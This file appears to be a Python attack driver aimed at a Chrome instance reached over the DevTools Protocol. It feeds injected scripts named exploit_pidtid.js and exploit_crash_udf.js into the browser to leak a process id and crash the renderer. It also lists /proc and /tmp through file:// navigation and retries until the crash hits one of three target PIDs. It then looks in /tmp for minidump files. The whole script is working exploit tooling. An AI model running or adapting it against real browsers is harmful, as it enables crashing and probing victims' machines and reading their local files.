import subprocess, re, time, json
targets={3401,3574,3883}
def run(cmd, timeout=15):
    try:
        return subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=timeout).stdout
    except subprocess.TimeoutExpired:
        return ''
def cdp_alive():
    return 'webSocketDebuggerUrl' in run("curl -s -m 2 http://192.168.9.96:9222/json")
def launch():
    run('timeout 15 python3 work/launch_peter.py >/dev/null 2>&1')
    for _ in range(5):
        time.sleep(1)
        if cdp_alive(): return
def evalpid():
    out=run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_pidtid.js)"')
    m=re.search(r'ret=(\d+)', out)
    return int(m.group(1))>>16 if m else None
def outer_pids():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///proc/'")
    try:
        d=json.loads(out)
        return set(int(n) for n in re.findall(r'addRow\("([^"]+)"', d['html']) if n.isdigit())
    except Exception:
        return set()
def crash():
    run('timeout 15 node work/cdp_eval.mjs "$(cat /tmp/exploit_crash_udf.js)" >/dev/null 2>&1')
    time.sleep(1)
def list_tmp():
    out=run("timeout 15 node /tmp/cdp_nav_html.mjs 'file:///tmp/'")
    try:
        d=json.loads(out)
        return re.findall(r'addRow\("([^"]+)"', d['html'])
    except Exception:
        return []
if not cdp_alive(): launch()
outer=outer_pids()
print('outer targets present:', {t:(t in outer) for t in targets}, flush=True)
for i in range(30):
    if not cdp_alive(): launch()
    pid=evalpid()
    if pid is None:
        launch(); pid=evalpid()
    print('cycle',i,'inner',pid,'targets_present',{t:(t in outer) for t in targets}, flush=True)
    if pid in targets and pid in outer:
        print('HIT',pid, flush=True)
        crash()
        time.sleep(1)
        if not cdp_alive(): launch()
        names=list_tmp()
        print('minidumps:', [n for n in names if n.startswith('minidump-')], flush=True)
        break
    crash()
    if i%5==4:
        outer=outer_pids()
